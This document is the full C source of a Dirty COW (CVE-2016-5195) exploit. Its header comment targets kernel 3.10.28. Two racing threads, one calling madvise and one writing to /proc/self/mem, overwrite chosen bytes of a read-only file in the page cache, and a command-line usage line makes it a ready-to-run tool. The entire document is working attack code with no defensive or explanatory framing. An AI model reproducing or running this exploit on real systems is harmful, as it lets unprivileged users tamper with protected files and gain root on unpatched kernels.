/* DirtyCow page-cache patcher (CVE-2016-5195) for kernel 3.10.28.
 * Overwrites the first <len> bytes of a read-only mapped file via the
 * /proc/self/mem + madvise(MADV_DONTNEED) race. RAM-only: a reboot
 * restores the original file from disk. */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <pthread.h>
#include <sys/mman.h>
#include <sys/stat.h>

static int stop = 0;
static void *map;
static const char *patchbuf;
static int patchlen;
static off_t patchoff = 0;

void *madvise_thread(void *arg) {
    (void)arg;
    off_t off = patchoff & ~0xFFFL;
    for (long i = 0; i < 200000000L && !stop; i++) {
        madvise((char *)map + off, 0x2000, MADV_DONTNEED);
    }
    return NULL;
}

void *procselfmem_thread(void *arg) {
    (void)arg;
    int f = open("/proc/self/mem", O_RDWR);
    int written = 0;
    for (long i = 0; i < 200000000L && !stop; i++) {
        lseek(f, (off_t)((uintptr_t)map + patchoff + written), SEEK_SET);
        ssize_t n = write(f, patchbuf + written, patchlen - written);
        if (n > 0) {
            written += (int)n;
            if (written >= patchlen) {
                /* verify from the mapping */
                if (memcmp((char *)map + patchoff, patchbuf, patchlen) == 0) {
                    stop = 1;
                    break;
                }
                written = 0;
            }
        }
    }
    close(f);
    return NULL;
}

int main(int argc, char **argv) {
    /* usage: dcow <file> <patchfile> <len> [offset] */
    if (argc < 4) {
        printf("usage: %s <file> <patchfile> <len> [offset]\n", argv[0]);
        return 1;
    }
    const char *target = argv[1];
    const char *patchfile = argv[2];
    patchlen = atoi(argv[3]);
    patchoff = (argc > 4) ? (off_t)strtoul(argv[4], NULL, 0) : 0;

    FILE *pf = fopen(patchfile, "rb");
    if (!pf) { perror("patchfile"); return 1; }
    patchbuf = malloc(patchlen);
    if (fread((void *)patchbuf, 1, patchlen, pf) != (size_t)patchlen) {
        printf("patch file too small\n");
        return 1;
    }
    fclose(pf);

    int f = open(target, O_RDONLY);
    if (f < 0) { perror("target"); return 1; }
    map = mmap(NULL, 0x1000 + (size_t)patchoff + (size_t)patchlen, PROT_READ, MAP_PRIVATE, f, 0);
    if (map == MAP_FAILED) { perror("mmap"); return 1; }
    printf("mapped %s at %p, patching %d bytes at offset 0x%lx\n", target, map, patchlen, (unsigned long)patchoff);

    pthread_t t1, t2;
    pthread_create(&t1, NULL, madvise_thread, NULL);
    pthread_create(&t2, NULL, procselfmem_thread, NULL);
    pthread_join(t2, NULL);
    stop = 1;

    if (memcmp((char *)map + patchoff, patchbuf, patchlen) == 0) {
        printf("PATCH SUCCESS: page cache patched at offset\n");
        return 0;
    }
    printf("PATCH FAILED after max iterations\n");
    return 2;
}
